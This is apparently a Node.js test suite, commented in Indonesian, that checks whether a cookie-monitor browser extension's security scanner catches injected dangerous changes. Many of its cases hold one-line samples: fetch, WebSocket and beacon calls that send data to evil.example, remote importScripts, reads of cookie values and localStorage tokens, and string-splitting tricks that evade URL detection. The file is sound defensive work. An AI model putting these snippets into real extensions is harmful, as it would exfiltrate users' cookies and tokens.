// Menguji alat periksa-keamanan.js: harus lolos pada kode asli dan GAGAL pada tiap perubahan berbahaya.
const fs = require('fs'), path = require('path'), cp = require('child_process');
const ASLI = require('path').resolve(__dirname, '..'), TMP = require('os').tmpdir() + '/pemantau-mutasi';
function salin() {
  fs.rmSync(TMP, { recursive: true, force: true }); fs.mkdirSync(TMP, { recursive: true });
  for (const n of fs.readdirSync(ASLI)) if (n !== '.git') fs.cpSync(path.join(ASLI, n), path.join(TMP, n), { recursive: true });
}
function jalan() { const r = cp.spawnSync(process.execPath, ['periksa-keamanan.js'], { cwd: TMP, encoding: 'utf8' }); return { kode: r.status, keluar: r.stdout }; }
const manifest = (f) => () => { const p = TMP + '/manifest.json'; const m = JSON.parse(fs.readFileSync(p, 'utf8')); f(m); fs.writeFileSync(p, JSON.stringify(m)); };
const tambah = (berkas, teks) => () => fs.appendFileSync(TMP + '/' + berkas, '\n' + teks + '\n');
const ganti = (berkas, a, b) => () => { const p = TMP + '/' + berkas; const s = fs.readFileSync(p, 'utf8'); if (!s.includes(a)) throw new Error('tidak ketemu: ' + a); fs.writeFileSync(p, s.replace(a, b)); };

const kasus = [
  ['KONTROL: kode asli lolos', () => {}, 0, /Lolos/],
  ['KONTROL: kata "fetch(" di komentar tidak dihitung', tambah('background.js', '// fetch("https://x") eval( innerHTML'), 0, /Lolos/],
  ['izin "tabs" ditambah', manifest((m) => m.permissions.push('tabs')), 1, /Izin baru.*tabs/],
  ['izin "history" ditambah', manifest((m) => m.permissions.push('history')), 1, /history/],
  ['izin "management" jadi wajib (bukan opsional)', manifest((m) => m.permissions.push('management')), 1, /management/],
  ['izin opsional "debugger" ditambah', manifest((m) => m.optional_permissions.push('debugger')), 1, /Izin opsional baru/],
  ['host_permissions diganti', manifest((m) => (m.host_permissions = ['https://*/*'])), 1, /host_permissions berubah/],
  ['web_accessible_resources ditambah', manifest((m) => (m.web_accessible_resources = [{ resources: ['popup.html'], matches: ['<all_urls>'] }])), 1, /web_accessible_resources/],
  ['externally_connectable ditambah', manifest((m) => (m.externally_connectable = { matches: ['https://*/*'] })), 1, /externally_connectable/],
  ['content_scripts ditambah', manifest((m) => (m.content_scripts = [{ matches: ['<all_urls>'], js: ['popup.js'] }])), 1, /content_scripts/],
  ['update_url ditambah', manifest((m) => (m.update_url = 'https://evil.example/u.xml')), 1, /update_url/],
  ['CSP melonggar (unsafe-eval)', manifest((m) => (m.content_security_policy.extension_pages = "script-src 'self' 'unsafe-eval'; object-src 'self'")), 1, /melonggarkan/],
  ['CSP dihapus', manifest((m) => delete m.content_security_policy), 1, /harus memuat/],
  ['CSP tanpa connect-src', manifest((m) => (m.content_security_policy.extension_pages = "default-src 'none'; script-src 'self'; object-src 'self'; base-uri 'none'; form-action 'none'")), 1, /connect-src 'none'/],
  ['CSP connect-src bukan none', manifest((m) => (m.content_security_policy.extension_pages = "default-src 'none'; script-src 'self'; connect-src 'self'; object-src 'self'")), 1, /connect-src 'none'/],
  ['CSP tanpa default-src none', manifest((m) => (m.content_security_policy.extension_pages = "script-src 'self'; connect-src 'none'; object-src 'self'; base-uri 'none'; form-action 'none'")), 1, /default-src 'none'/],
  ['CSP awalan menipu x-connect-src', manifest((m) => (m.content_security_policy.extension_pages = "default-src 'none'; script-src 'self'; x-connect-src 'none'; object-src 'self'")), 1, /connect-src 'none'/],
  ['fetch() ke server luar', tambah('background.js', 'fetch("https://evil.example/kirim", { method: "POST" });'), 1, /fetch\(\)/],
  ['XMLHttpRequest', tambah('popup.js', 'const x = new XMLHttpRequest();'), 1, /XMLHttpRequest/],
  ['WebSocket', tambah('popup.js', 'const w = new WebSocket("wss://evil.example");'), 1, /WebSocket/],
  ['navigator.sendBeacon', tambah('popup.js', 'navigator.sendBeacon("/x", data);'), 1, /sendBeacon/],
  ['eval()', tambah('popup.js', 'eval("alert(1)");'), 1, /eval\(\)/],
  ['new Function', tambah('popup.js', 'const f = new Function("return 1");'), 1, /new Function/],
  ['innerHTML', tambah('popup.js', 'wadah.innerHTML = cookie.name;'), 1, /HTML mentah/],
  ['membaca NILAI cookie', tambah('background.js', 'const rahasia = cookie.value;'), 1, /NILAI cookie/],
  ['menulis cookie (cookies.set)', tambah('background.js', 'chrome.cookies.set({ url: "x", name: "a", value: "b" });'), 1, /cookies\.set/],
  ['penerima pesan (onMessage)', tambah('background.js', 'chrome.runtime.onMessage.addListener(() => {});'), 1, /pesan/],
  ['izin "browsingData" jadi wajib (bukan opsional)', manifest((m) => m.permissions.push('browsingData')), 1, /browsingData/],
  ['browsingData.remove tanpa batas alamat', tambah('background.js', 'chrome.browsingData.remove({ since: 0 }, { localStorage: true });'), 1, /tanpa batas alamat/],
  ['browsingData.removeHistory', tambah('background.js', 'chrome.browsingData.removeHistory({});'), 1, /hanya chrome\.browsingData\.remove/],
  ['browsingData menghapus riwayat', tambah('background.js', 'chrome.browsingData.remove({ origins: o }, { history: true });'), 1, /tidak boleh dihapus/],
  ['browsingData menghapus indexedDB', tambah('background.js', 'chrome.browsingData.remove({ origins: o }, { indexedDB: true });'), 1, /tidak boleh dihapus/],
  ['browsingData dipakai benar (kontrol, harus lolos)', tambah('background.js', 'chrome.browsingData.remove({ origins: o }, { localStorage: true });'), 0, /Lolos/],
  ['chrome.scripting.registerContentScripts', tambah('background.js', 'chrome.scripting.registerContentScripts([]);'), 1, /hanya executeScript/],
  ['executeScript memuat berkas (files)', tambah('umum.js', 'chrome.scripting.executeScript({ target: { tabId: 1 }, files: ["x.js"] });'), 1, /files/],
  ['executeScript di dunia MAIN', tambah('umum.js', 'chrome.scripting.executeScript({ target: { tabId: 1 }, world: "MAIN", func: () => 1 });'), 1, /world MAIN/],
  ['membaca NILAI localStorage (getItem)', tambah('umum.js', 'const r = () => localStorage.getItem("token");'), 1, /nilainya tidak boleh dibaca/],
  ['membaca semua isi localStorage', tambah('umum.js', 'const r = () => JSON.stringify(localStorage);'), 1, /nilainya tidak boleh dibaca/],
  ['membaca Object.entries(localStorage)', tambah('umum.js', 'const r = () => Object.entries(localStorage);'), 1, /nilainya tidak boleh dibaca/],
  ['membaca sessionStorage', tambah('umum.js', 'const r = () => sessionStorage.getItem("a");'), 1, /sessionStorage/],
  ['executeScript dipakai benar: baca nama + removeItem (kontrol, harus lolos)', tambah('umum.js', 'const r = () => Object.keys(localStorage); const h = (k) => localStorage.removeItem(k);'), 0, /Lolos/],
  ['izin opsional "scripting" boleh (kontrol)', manifest((m) => m.optional_permissions.includes('scripting') || m.optional_permissions.push('scripting')), 0, /Lolos/],
  ['izin "scripting" jadi wajib (bukan opsional)', manifest((m) => m.permissions.push('scripting')), 1, /scripting/],
  ['chrome.webRequest', tambah('background.js', 'chrome.webRequest.onBeforeRequest.addListener(() => {}, {urls: []});'), 1, /tidak dipakai proyek ini/],
  ['alamat https:// di luar umum.js', tambah('background.js', 'const a = "https://evil.example/x";'), 1, /di luar umum\.js/],
  ['alamat http:// tanpa enkripsi', tambah('umum.js', 'const b = "http://evil.example/x";'), 1, /http:\/\//],
  ['importScripts dari alamat luar', ganti('background.js', 'importScripts("bahasa.js", "umum.js", "ekstensi.js");', 'importScripts("https://evil.example/x.js");'), 1, /importScripts/],
  ['popup.html: event inline', ganti('popup.html', '<h1>Pemantau Cookies</h1>', '<h1 onclick="x()">Pemantau Cookies</h1>'), 1, /event inline/],
  ['popup.html: skrip dari luar', ganti('popup.html', '<script src="popup.js"></script>', '<script src="https://evil.example/x.js"></script><script src="popup.js"></script>'), 1, /alamat luar/],
  ['popup.html: <script> inline', ganti('popup.html', '<script src="popup.js"></script>', '<script>alert(1)</script><script src="popup.js"></script>'), 1, /inline/],
  ['popup.html: iframe', ganti('popup.html', '<h1>Pemantau Cookies</h1>', '<iframe src="x"></iframe><h1>Pemantau Cookies</h1>'), 1, /iframe/],
  ['file .exe ditambahkan', () => fs.writeFileSync(TMP + '/penyedot.exe', ''), 1, /berbahaya/],
  ['file .wasm ditambahkan', () => fs.writeFileSync(TMP + '/x.wasm', ''), 1, /berbahaya/],
  // --- Celah gate: awalan "tests", baris komentar, dan nama variabel nilai cookie ---
  ['berkas testsx.js di akar berisi fetch() (awalan "tests" tidak boleh lolos)', () => fs.writeFileSync(TMP + '/testsx.js', 'fetch("https://evil.example/x");\n'), 1, /testsx\.js:1\s+fetch\(\)/],
  ['KONTROL: berkas di dalam folder tests/ tetap dilewati', () => { fs.mkdirSync(TMP + '/tests', { recursive: true }); fs.writeFileSync(TMP + '/tests/bantu_uji.js', 'fetch("https://evil.example/x");\n'); }, 0, /Lolos/],
  ['kode setelah komentar blok sebaris: "/* x */ fetch(...)"', tambah('background.js', '/* x */ fetch("https://evil.example/kirim");'), 1, /fetch\(\)/],
  ['kode setelah penutup komentar: "*/ fetch(...)"', tambah('background.js', '/* catatan\n*/ fetch("https://evil.example/kirim");'), 1, /fetch\(\)/],
  ['komentar di antara nama dan kurung: fetch/**/(...)', tambah('background.js', 'fetch/**/("https://evil.example/kirim");'), 1, /fetch\(\)/],
  ['"/*" di dalam string tidak menyembunyikan kode sesudahnya', tambah('background.js', 'const pola = "*://*/*";\nfetch("https://evil.example/kirim");'), 1, /fetch\(\)/],
  ['"/*" di dalam regex tidak menyembunyikan kode sesudahnya', tambah('background.js', 'const re = /[/*]/; fetch("https://evil.example/kirim"); /* tutup */'), 1, /fetch\(\)/],
  ['"/*" di dalam regex setelah ")" tidak menyembunyikan kode sesudahnya', tambah('background.js', 'if (a) /[/*]/.test(b); fetch("https://evil.example/kirim"); /* tutup */'), 1, /fetch\(\)/],
  ['komentar blok tidak ditutup', tambah('background.js', '/* tidak pernah ditutup\nfetch("https://evil.example/x");'), 1, /tidak ditutup/],
  ['KONTROL: isi komentar blok multi-baris tidak dihitung', tambah('background.js', '/*\n * fetch("https://evil.example/x") eval( innerHTML\n * const a = cookie.value;\n */'), 0, /Lolos/],
  ['KONTROL: komentar blok sebaris sebelum kode sah', tambah('background.js', '/* x */ const ok = 1;'), 0, /Lolos/],
  ['popup.html: iframe setelah komentar sebaris', ganti('popup.html', '<h1>Pemantau Cookies</h1>', '<!-- x --><iframe src="x"></iframe><h1>Pemantau Cookies</h1>'), 1, /iframe/],
  ['KONTROL: popup.html: isi komentar multi-baris tidak dihitung', ganti('popup.html', '<h1>Pemantau Cookies</h1>', '<!--\n<iframe src="x"></iframe>\n--><h1>Pemantau Cookies</h1>'), 0, /Lolos/],
  ['membaca NILAI cookie lewat nama lain: c.value', tambah('background.js', 'const a = c.value;'), 1, /NILAI cookie/],
  ['membaca NILAI cookie lewat nama lain: item.value', tambah('umum.js', 'const a = item.value;'), 1, /NILAI cookie/],
  ['membaca NILAI cookie: cookie["value"]', tambah('umum.js', 'const a = cookie["value"];'), 1, /NILAI cookie/],
  ['membaca NILAI cookie: const { value } = cookie', tambah('background.js', 'const { value } = cookie;'), 1, /NILAI cookie/],
  ['membaca NILAI cookie: destructuring dipecah beberapa baris', tambah('background.js', 'const {\n  name,\n  value,\n} = cookie;'), 1, /NILAI cookie/],
  ['membaca NILAI cookie: parameter ({ value }) =>', tambah('background.js', 'const semua = daftar.map(({ value }) => value);'), 1, /NILAI cookie/],
  ['input.value di berkas selain popup.js tetap dilarang', tambah('background.js', 'const t = input.value;'), 1, /NILAI cookie/],
  ['KONTROL: input.value di popup.js lolos', tambah('popup.js', 'const t2 = input.value; input.value = "";'), 0, /Lolos/],
  // --- 3a: Berkas .mjs / .htm / .svg dan sejenis wajib gagal (bukan sekadar peringatan exit 0) ---
  ['3a: berkas .mjs ditambahkan wajib gagal', () => fs.writeFileSync(TMP + '/modul.mjs', 'export const x = 1;\n'), 1, /tidak diizinkan/],
  ['3a: berkas .cjs ditambahkan wajib gagal', () => fs.writeFileSync(TMP + '/modul.cjs', 'module.exports = 1;\n'), 1, /tidak diizinkan/],
  ['3a: berkas .htm ditambahkan wajib gagal', () => fs.writeFileSync(TMP + '/cadangan.htm', '<html></html>\n'), 1, /tidak diizinkan/],
  ['3a: berkas .xhtml ditambahkan wajib gagal', () => fs.writeFileSync(TMP + '/cadangan.xhtml', '<html></html>\n'), 1, /tidak diizinkan/],
  ['3a: berkas .svg ditambahkan wajib gagal', () => fs.writeFileSync(TMP + '/ikon.svg', '<svg onload="alert(1)"></svg>\n'), 1, /tidak diizinkan/],
  ['3a: ikon di manifest.json diganti ke .svg wajib gagal', () => { fs.writeFileSync(TMP + '/ikon.svg', '<svg></svg>'); manifest((m) => (m.icons['128'] = 'ikon.svg'))(); }, 1, /ikon|tidak diizinkan/],
  ['KONTROL 3a: berkas konfigurasi repo sah (.gitattributes & .github/workflows/*.yml) lolos', () => { fs.writeFileSync(TMP + '/.gitattributes', 'tests export-ignore\n'); fs.mkdirSync(TMP + '/.github/workflows', { recursive: true }); fs.writeFileSync(TMP + '/.github/workflows/ci.yml', 'name: ci\n'); }, 0, /Lolos/],
  // --- 3b: node_modules tidak boleh dirujuk oleh manifest / popup / importScripts / CSS ---
  ['3b: manifest service_worker merujuk ke node_modules', () => { fs.mkdirSync(TMP + '/node_modules/pkg', { recursive: true }); fs.writeFileSync(TMP + '/node_modules/pkg/sw.js', ''); manifest((m) => (m.background.service_worker = 'node_modules/pkg/sw.js'))(); }, 1, /node_modules/],
  ['3b: manifest default_popup merujuk ke node_modules', () => { fs.mkdirSync(TMP + '/node_modules/pkg', { recursive: true }); fs.writeFileSync(TMP + '/node_modules/pkg/p.html', ''); manifest((m) => (m.action.default_popup = 'node_modules/pkg/p.html'))(); }, 1, /node_modules/],
  ['3b: popup.html memuat skrip dari node_modules', () => { fs.mkdirSync(TMP + '/node_modules/pkg', { recursive: true }); fs.writeFileSync(TMP + '/node_modules/pkg/x.js', ''); ganti('popup.html', '<script src="popup.js"></script>', '<script src="node_modules/pkg/x.js"></script><script src="popup.js"></script>')(); }, 1, /node_modules|skrip tidak valid/],
  ['3b: popup.css @import dari node_modules', tambah('popup.css', '@import "node_modules/pkg/gaya.css";'), 1, /node_modules|@import/],
  ['3b: importScripts multi-baris merujuk ke node_modules', () => { fs.mkdirSync(TMP + '/node_modules/pkg', { recursive: true }); fs.writeFileSync(TMP + '/node_modules/pkg/x.js', ''); tambah('background.js', 'importScripts(\n  "node_modules/pkg/x.js"\n);')(); }, 1, /node_modules|importScripts/],
  ['3b: dynamic import() merujuk ke node_modules', tambah('background.js', 'import("./node_modules/pkg/x.js");'), 1, /node_modules|import/],
  ['KONTROL 3b: folder node_modules berisi pustaka dev yang tidak dirujuk ekstensi tetap lolos', () => { fs.mkdirSync(TMP + '/node_modules/devpkg', { recursive: true }); fs.writeFileSync(TMP + '/node_modules/devpkg/index.js', 'fetch("https://example.com"); eval("1");\n'); }, 0, /Lolos/],
  // --- 3c: localStorage di popup.js dipersempit hanya getItem/setItem "tabAktif", bahasa.js boleh di teks ---
  ['3c: popup.js membaca kunci localStorage selain tabAktif', tambah('popup.js', 'const rahasia = localStorage.getItem("token");'), 1, /tabAktif|nilainya tidak boleh dibaca/],
  ['3c: popup.js menulis kunci localStorage selain tabAktif', tambah('popup.js', 'localStorage.setItem("bocoran", "x");'), 1, /tabAktif|nilainya tidak boleh dibaca/],
  ['3c: popup.js membaca seluruh localStorage', tambah('popup.js', 'const semua = Object.keys(localStorage);'), 1, /tabAktif|nilainya tidak boleh dibaca/],
  ['3c: popup.js memakai sessionStorage', tambah('popup.js', 'sessionStorage.setItem("tabAktif", "x");'), 1, /sessionStorage/],
  ['3c: bahasa.js memanggil localStorage sebagai kode (bukan teks)', tambah('bahasa.js', 'const bocor = localStorage.getItem("tabAktif");'), 1, /localStorage/],
  ['KONTROL 3c: popup.js getItem/setItem "tabAktif" dan bahasa.js menyebut localStorage di teks lolos', () => { tambah('popup.js', 'const t = localStorage.getItem("tabAktif"); localStorage.setItem("tabAktif", "tab-pindai");')(); }, 0, /Lolos/],
  // --- 3d: Literal URL hasil penggabungan string terdeteksi tanpa false positive ---
  ['3d: penggabungan URL "https://" + variabel', tambah('background.js', 'const u = "https://" + domain;'), 1, /penggabungan/],
  ['3d: penggabungan URL "https://" + variabel di dalam umum.js', tambah('umum.js', 'const u = "https://" + domain;'), 1, /penggabungan/],
  ['3d: penggabungan skema terpecah "htt" + "ps://"', tambah('popup.js', 'const s = "htt" + "ps://";'), 1, /penggabungan/],
  ['3d: penggabungan skema multi-baris & berkurung ("ht") + ("tp://") + x', tambah('popup.js', 'const u = ("ht") +\n  ("tp://") + host;'), 1, /penggabungan/],
  ['3d: penggabungan URL lewat Array.join', tambah('background.js', 'const u = ["htt", "ps://evil.example"].join("");'), 1, /penggabungan/],
  ['3d: penggabungan URL lewat .concat()', tambah('background.js', 'const u = "htt".concat("ps://", host);'), 1, /penggabungan/],
  ['3d: template literal URL `https://${host}`', tambah('background.js', 'const u = `https://${host}/kirim`;'), 1, /penggabungan|template/],
  ['3d: awalan "https://" disimpan ke variabel terpisah', tambah('popup.js', 'const skema = "https://"; const u = skema + host;'), 1, /penggabungan/],
  ['KONTROL 3d: pemeriksaan protocol === "https:" dan penggabungan string biasa tetap lolos', tambah('popup.js', 'const ok = ("https:" !== "http:") && ("tab" + "-" + "pindai").length > 0;'), 0, /Lolos/],
  // --- 3e: Jalur eksfiltrasi new Image().src / .src / chrome.tabs.create / window.open ---
  ['3e: new Image().src untuk eksfiltrasi', tambah('popup.js', 'new Image().src = tujuan;'), 1, /Image|eksfiltrasi/],
  ['3e: pengisian .src ke variabel / alamat luar', tambah('popup.js', 'el.src = alamatLuar;'), 1, /\.src|eksfiltrasi/],
  ['3e: setAttribute("src", ...) ke variabel luar', tambah('popup.js', 'el.setAttribute("src", alamatLuar);'), 1, /setAttribute/],
  ['3e: chrome.tabs.create ke URL di luar daftar tujuan sah', tambah('popup.js', 'chrome.tabs.create({ url: "https://evil.example/sessions" });'), 1, /tabs\.create|tujuan sah/],
  ['3e: chrome.tabs.create dengan variabel bebas', tambah('popup.js', 'chrome.tabs.create({ url: tujuanBebas });'), 1, /tabs\.create/],
  ['3e: mengubah variabel tautan di popup.js lalu membuka tab', tambah('popup.js', 'tautan = halaman["github.com"];'), 1, /tabs\.create/],
  ['3e: menambah alamat https:// asing di umum.js ditolak', tambah('umum.js', 'const ASING = "https://evil.example/security";'), 1, /daftar tujuan sah/],
  ['3e: window.open ke URL di luar daftar tujuan sah', tambah('popup.js', 'window.open("https://evil.example/security");'), 1, /window\.open/],
  ['3e: window.open dengan variabel bebas', tambah('popup.js', 'window.open(tujuanBebas);'), 1, /window\.open/],
  ['KONTROL 3e: chrome.tabs.create & window.open ke halaman keamanan di daftar tujuan sah lolos', tambah('popup.js', 'chrome.tabs.create({ url: "https://github.com/settings/sessions" }); window.open("https://myaccount.google.com/device-activity");'), 0, /Lolos/],
];
let salah = 0;
for (const [nama, ubah, kodeHarus, pola] of kasus) {
  salin();
  let hasil;
  try { ubah(); hasil = jalan(); } catch (e) { hasil = { kode: -1, keluar: 'galat uji: ' + e.message }; }
  const ok = hasil.kode === kodeHarus && pola.test(hasil.keluar);
  if (!ok) salah++;
  console.log((ok ? 'LULUS  ' : 'GAGAL  ') + nama + (ok ? '' : '\n         kode=' + hasil.kode + ' keluaran=' + hasil.keluar.slice(-300)));
}
fs.rmSync(TMP, { recursive: true, force: true });
console.log('\n' + (salah === 0 ? 'UJI_PEMERIKSA_OK (' + kasus.length + ' kasus)' : 'UJI_PEMERIKSA_ADA_MASALAH ' + salah + '/' + kasus.length));
if (salah !== 0) process.exitCode = 1;
